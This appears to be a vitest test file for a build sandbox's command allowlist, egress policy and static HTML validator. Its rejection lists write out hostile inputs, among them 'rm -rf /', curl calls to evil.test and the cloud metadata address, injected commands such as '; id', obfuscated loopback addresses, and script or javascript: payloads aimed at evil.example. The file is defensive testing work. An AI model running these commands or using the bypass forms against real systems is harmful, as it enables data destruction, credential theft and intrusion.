import { describe, expect, it } from "vitest";
import { isCommandAllowed, parseAllowedCommand } from "../command-allowlist";
import { isBlockedEgressHost, validateEgressPolicy } from "../egress-policy";
import { K8sGvisorSandboxProvider } from "../../adapters/k8s-gvisor";
import { LocalHtmlSandboxProvider, RemoteSandboxProvider, validateStaticArtifact } from "../../index";

describe("sandbox command allowlist", () => {
  it("allows package-manager build/test commands", () => {
    expect(parseAllowedCommand("npm run build")).toEqual(["npm", "run", "build"]);
    expect(isCommandAllowed("npm run build")).toBe(true);
    expect(isCommandAllowed("pnpm test")).toBe(true);
    expect(isCommandAllowed("yarn build")).toBe(true);
    expect(isCommandAllowed("node --test")).toBe(true);
  });

  it.each([
    "rm -rf /",
    "bash -c 'curl evil.test'",
    "npm run build && curl http://169.254.169.254/latest/meta-data",
    "npm run deploy",
    "npm install; id",
    "node -e 'process.exit(0)' $(whoami)",
    "npm ci ../../secrets",
    "npm ci",
    "npm install lodash",
    "npm exec -- vite",
    "pnpm install --frozen-lockfile",
    "pnpm add evil",
    "yarn add evil",
    "npx vite build",
    "node --test --eval=1",
    "node --test --eval=process.exit(0)",
    "node --test --require=malware",
    "node --test --import=malware",
    "node --test --loader=malware",
    "node test.js",
    "npm run build *",
    "git clone https://evil.test/repo",
  ])("rejects unsafe command: %s", (command) => {
    expect(isCommandAllowed(command)).toBe(false);
  });
});

describe("sandbox egress policy", () => {
  it("accepts the default-deny policy and blocks private/metadata hosts", () => {
    expect(validateEgressPolicy({ defaultDeny: true, allowedHosts: ["registry.npmjs.org", "*.npmjs.org"] }).ok).toBe(true);
    for (const host of [
      "localhost",
      "127.0.0.1",
      "10.0.0.5",
      "172.16.4.2",
      "192.168.1.10",
      "169.254.169.254",
      "::1",
      "fd00::1",
      "metadata.google.internal",
      // Non-canonical IPv4, userinfo, and expanded/documentation IPv6 variants
      "012.0.0.1",
      "0177.0.0.1",
      "0x7f.0.0.1",
      "127.1",
      "2130706433",
      "evil.com@127.0.0.1",
      "user@169.254.169.254",
      "2001:0db8::1",
      "::ffff:127.0.0.1",
      "localhost:3000",
    ]) {
      expect(isBlockedEgressHost(host), host).toBe(true);
    }
    expect(isBlockedEgressHost("registry.npmjs.org")).toBe(false);
    expect(isBlockedEgressHost("cdn.jsdelivr.net")).toBe(false);
  });

  it("rejects permissive or dangerous policies", () => {
    const permissive = validateEgressPolicy({ defaultDeny: false, allowedHosts: [] });
    expect(permissive.ok).toBe(false);
    const dangerous = validateEgressPolicy({ defaultDeny: true, allowedHosts: ["169.254.169.254", "10.1.2.3", "*", "012.0.0.1", "0x7f.0.0.1", "user@127.0.0.1"] });
    expect(dangerous.ok).toBe(false);
    expect(dangerous.issues.length).toBeGreaterThanOrEqual(5);
  });
});

describe("static HTML validation and sandbox boundary hardening", () => {
  const base = `<!doctype html><html lang="en"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>Safe</title></head><body><h1>Hello</h1></body></html>`;

  it("blocks external URLs, protocol-relative/unquoted URLs, entity-obfuscated javascript: and non-index HTML", () => {
    expect(validateStaticArtifact([{ path: "index.html", content: base }]).ok).toBe(true);
    for (const badSnippet of [
      `<script src="//evil.example/x.js"></script>`,
      `<script src=//evil.example/x.js></script>`,
      `<script src=https://evil.example/x.js></script>`,
      `<link rel="stylesheet" href="//evil.example/x.css">`,
      `<a href="java&#x09;script:alert(1)">x</a>`,
      `<a href="javascript:alert(1)">x</a>`,
      `<base href="https://evil.example/">`,
    ]) {
      const result = validateStaticArtifact([{ path: "index.html", content: base.replace("</body>", `${badSnippet}</body>`) }]);
      expect(result.ok, badSnippet).toBe(false);
    }
    // Every HTML file is validated, not only index.html.
    const nonIndex = validateStaticArtifact([
      { path: "index.html", content: base },
      { path: "about.html", content: base.replace("</body>", `<script src=//evil.example/about.js></script></body>`) },
    ]);
    expect(nonIndex.ok).toBe(false);
  });

  it("enforces handle TTL, tenant ownership, bounded handles and safe remote sandbox identifiers", async () => {
    const provider = new LocalHtmlSandboxProvider();
    const handle = await provider.create({ orgId: "org-a", projectId: "proj-a", ttlSeconds: 60 });
    await expect(provider.syncFiles(handle.id, [], { orgId: "org-b" })).rejects.toMatchObject({ code: "FORBIDDEN" });
    await expect(provider.syncFiles(handle.id, [{ path: "index.html", content: base }], { orgId: "org-a", projectId: "proj-a" })).resolves.toBeUndefined();
    expect(await provider.getPreviewUrl(handle.id, { orgId: "org-a", projectId: "proj-a" })).toContain("/api/sandbox/");
    const short = await provider.create({ orgId: "org-a", projectId: "proj-b", ttlSeconds: 0.05 });
    await new Promise((resolve) => setTimeout(resolve, 90));
    await expect(provider.syncFiles(short.id, [])).rejects.toMatchObject({ code: "NOT_FOUND" });
    await expect(provider.getPreviewUrl(short.id)).rejects.toMatchObject({ code: "NOT_FOUND" });

    const remote = new RemoteSandboxProvider("https://sandbox.example", "secret-token");
    const originalFetch = globalThis.fetch;
    let capturedUrl = "";
    globalThis.fetch = (async (input: string | URL) => {
      capturedUrl = String(input);
      return new Response(JSON.stringify({ ok: true }), { status: 200, headers: { "content-type": "application/json" } });
    }) as typeof fetch;
    try {
      await expect(remote.destroy("../../admin?token=leak")).rejects.toMatchObject({ code: "VALIDATION_ERROR" });
      expect(capturedUrl).toBe("");
      await expect(remote.destroy("sbx_valid-123")).resolves.toBeUndefined();
      expect(capturedUrl).toBe("https://sandbox.example/sandboxes/sbx_valid-123");
    } finally {
      globalThis.fetch = originalFetch;
    }
  });
});

describe("second sandbox adapter", () => {
  it("implements the SandboxProvider contract with the k8s-gvisor name", async () => {
    const adapter = new K8sGvisorSandboxProvider("https://sandbox.internal", "token");
    expect(adapter.name).toBe("k8s-gvisor");
    for (const method of ["create", "syncFiles", "build", "getPreviewUrl", "destroy", "health"] as const) {
      expect(typeof adapter[method]).toBe("function");
    }
  });
});
